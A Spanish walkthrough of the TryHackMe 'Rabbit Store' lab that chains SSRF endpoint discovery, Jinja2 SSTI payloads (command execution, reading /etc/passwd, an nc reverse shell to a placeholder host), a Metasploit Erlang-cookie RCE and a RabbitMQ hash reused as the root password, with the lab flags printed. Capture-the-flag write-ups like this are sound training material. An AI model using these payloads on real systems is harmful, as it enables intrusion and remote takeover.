# Tienda de conejos (Rabbit Store)

Máquina de nivel **intermedio** de TryHackMe. El sitio `storage.cloudsite.thm` (redirige a `cloudsite.thm`) expone una API Flask con un chatbot que evalúa plantillas Jinja2: ahí está la entrada (SSTI). Después, un servicio RabbitMQ/Erlang expone una cookie que permite ganar una shell como `rabbitmq` y, mediante las definiciones exportadas del broker, escalar a `root`.

- Room: <https://tryhackme.com/room/rabbitstore>
- Walkthrough en vídeo: <https://youtu.be/BLEUNfBgNAg>
- IP del escaneo: `10.64.166.125`; host `forge`: `10.64.152.173`; atacante: `192.168.131.171`
- Dominio web: `storage.cloudsite.thm` → `http://cloudsite.thm`

## 1. Reconocimiento

```bash
nmap -sV -sC 10.64.166.125
```

![[Pasted image 20261126110857.png]]
*Salida del escaneo: puertos 22 (SSH) y 80 (Apache), con redirect a `cloudsite.thm`.*

Puertos relevantes:

- **22/tcp** → OpenSSH 8.9p1 Ubuntu 3ubuntu0.10.
- **80/tcp** → Apache httpd 2.4.52 (Ubuntu), redirige a `http://cloudsite.thm/`.
- El título del servicio avisa: `Did not follow redirect to http://cloudsite.thm/`, por lo que hay que resolver el dominio en `/etc/hosts`.

## 2. Registro y token JWT

La API permite registrar usuarios con `POST /api/register` y devuelve una cookie `jwt` (HS256). Esa cookie será necesaria para las llamadas posteriores.

```http
POST /api/register HTTP/1.1
Host: storage.cloudsite.thm
Content-Type: application/json

{"username":"...","password":"..."}
```

![[Pasted image 20261126120511.png]]
*Petición `POST /api/register` en Burp: la respuesta devuelve la cookie `jwt`.*

## 3. Subida por URL (SSRF) y descubrimiento de endpoints

El panel `/dashboard/active` ofrece dos formularios: **Upload From Localhost** y **Upload From URL**.

![[Pasted image 20261126120641.png]]
*Formulario «Upload From Localhost».*

El segundo acepta una URL y guarda el contenido en `/api/uploads/<uuid>`. Al indicar la documentación interna del servicio, `http://storage.cloudsite.thm:3000/api/docs`, el archivo subido contiene el listado de rutas de la API.

![[Pasted image 20261127000739.png]]
*«Upload From URL» completado: fichero guardado en `/api/uploads/f4af7687-…`.*

![[Pasted image 20261127002009.png]]
*Petición `GET` al fichero subido en Burp: el cuerpo revela los endpoints de la API.*

Endpoints descubiertos:

- `POST /api/register` — registro de usuarios.
- `/api/login` — inicio de sesión.
- `/api/upload` — subida de archivos.
- `/api/fetch_messeges_from_chatbot` — chatbot «en desarrollo» (el typo `messeges` está en la propia aplicación).

## 4. SSTI en el chatbot

Sin token, el endpoint responde `401 {"message": "Token not provided"}`; con `GET` responde `{"message": "GET method not allowed"}`.

![[Captura de pantalla 2026-11-27 000755.png]]
*`GET /api/fetch_messeges_from_chatbot` sin token: `401 Token not provided`.*

![[Pasted image 20261128225956.png]]
*Con `GET`: «GET method not allowed». La petición correcta es `POST` con la cookie JWT y un cuerpo JSON; el campo `username` se interpreta como plantilla Jinja2.*

Payloads de comprobación:

```json
{"username":"{{request.application.__globals__.__builtins__.__import__('subprocess').check_output('whoami', shell=True)}}"}
```

```json
{"username":"{{ get_flashed_messages.__globals__.__builtins__.open('/etc/passwd').read() }}"}
```

```json
{"username":"{{request.application.__globals__.__builtins__.eval('__import__(\"os\").popen(\"whoami\").read()')}}"}
```

```json
{"username":"{{request.application.__globals__.__builtins__.__import__('sys').modules['os'].popen('whoami').read()}}"}
```

```json
{"username":"{{config.__init__.__globals__.__builtins__.__import__('os').popen('cat /flag.txt').read()}}"}
```

Reverse shell (sustituir la IP y el puerto por el handler propio; en la sesión original se usó `10.10.192.103:1234`):

```json
{"username":"{{request.application.__globals__.__builtins__.eval('__import__(\"os\").popen(\"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc <IP> <PUERTO> >/tmp/f\").read()')}}"}
```

También se puede automatizar con SSTIMAP (el token JWT se sustituye por el obtenido en el registro):

```bash
python3.9 sstimap.py -u "http://storage.cloudsite.thm/api/fetch_messeges_from_chatbot" \
  -m POST -H "Content-Type: application/json" \
  --data '{"username":"*"}' --data-type json \
  -C "jwt=<TOKEN_JWT>"
```

## 5. Shell como `azrael` y flag de usuario

La reverse shell SSTI se recogió con Penelope:

![[Pasted image 20261128225923.png]]
*Sesión Penelope sobre `forge`: usuario `azrael`, directorio `chatbotServer` y contenido de `user.txt`.*

```bash
cat user.txt
# 98d3a30fa86523c5801444d317be0c47e
```

## 6. RCE por cookie de Erlang (RabbitMQ) → `rabbitmq`

El host ejecuta RabbitMQ/Erlang. Con la cookie de Erlang se puede usar el módulo de Metasploit `exploit/multi/misc/erlang_cookie_rce`:

```bash
msfconsole
search erlang
use exploit/multi/misc/erlang_cookie_rce
set cookie aYChmWBxJm9XuGDM
set RHOSTS 10.64.152.173
set LHOST 192.168.131.171
set LPORT 5555
run
```

![[Pasted image 20261128230222.png]]
*`search erlang`: módulo `exploit/multi/misc/erlang_cookie_rce`.*

![[Pasted image 20261128230254.png]]
*Opciones del módulo y asignación de `cookie`, `RHOSTS`, `LHOST` y `LPORT`.*

Nota: el puerto `4444` estaba ocupado por el handler de Penelope, por eso el listener se cambió al `5555`.

![[Pasted image 20261128230317.png]]
*Tras varios intentos fallidos en `4444`, el handler en `5555` abre la sesión como `rabbitmq`.*

![[Pasted image 20261128230343.png]]
*Shell como `uid=124(rabbitmq)`: `/root` da «Permission denied».*

![[Pasted image 20261128230412.png]]
*Exploración de `/var/lib` y `/var/lib/rabbitmq`; `rabbitmqctl` se ejecuta con `sudo` prefijado.*

Dentro de `/var/lib/rabbitmq/` están `.erlang.cookie` y `erl_crash.dump`. Con `rabbitmqctl` se listan los usuarios y el estado del clúster:

```bash
cd /var/lib/rabbitmq
rabbitmqctl list_users
rabbitmqctl cluster_status
rabbitmqctl export_definitions --node rabbit@forge kali.json
cat kali.json
```

![[Pasted image 20261128230456.png]]
*`.erlang.cookie`, `rabbitmqctl list_users` (con los `password_hash`) y `cluster_status`.*

![[Pasted image 20261128230529.png]]
*Exportación de definiciones a `kali.json` y primer fragmento del JSON.*

## 7. Hash de RabbitMQ → contraseña de `root`

El `kali.json` exportado contiene los `password_hash` de los usuarios de RabbitMQ en Base64 (algoritmo `rabbit_password_hashing_sha256`). El valor del usuario `administrator` decodificado a hexadecimal se usa como contraseña del sistema.

![[Pasted image 20261128230553.png]]
*Fragmento del JSON con los `password_hash` de `root` y `administrator`.*

![[Pasted image 20261128231420.png]]
*CyberChef: «From Base64» → «To Hex» sobre el hash de `administrator`.*

Contraseña usada en la captura:

```text
295d1d16a2617df6f7e6630527ff2f1ebb5c43b3f6ec614811ed194f98073585
```

## 8. Escalada a root y flag final

```bash
su
# Password: <el valor hexadecimal anterior>
cd /root
cat root.txt
# eabf7a0b05d3f2028f3e0465d2fd0852
```

![[Pasted image 20261128231355.png]]
*`su` con el valor hexadecimal: shell como `root` y contenido de `/root/root.txt`.*

Flags validadas en la sala:

![[Pasted image 20261128231333.png]]
*Respuestas de `user.txt` y `root.txt` marcadas como correctas en TryHackMe.*

- `user.txt`: `98d3a30fa86523c5801444d317be0c47e`
- `root.txt`: `eabf7a0b05d3f2028f3e0465d2fd0852`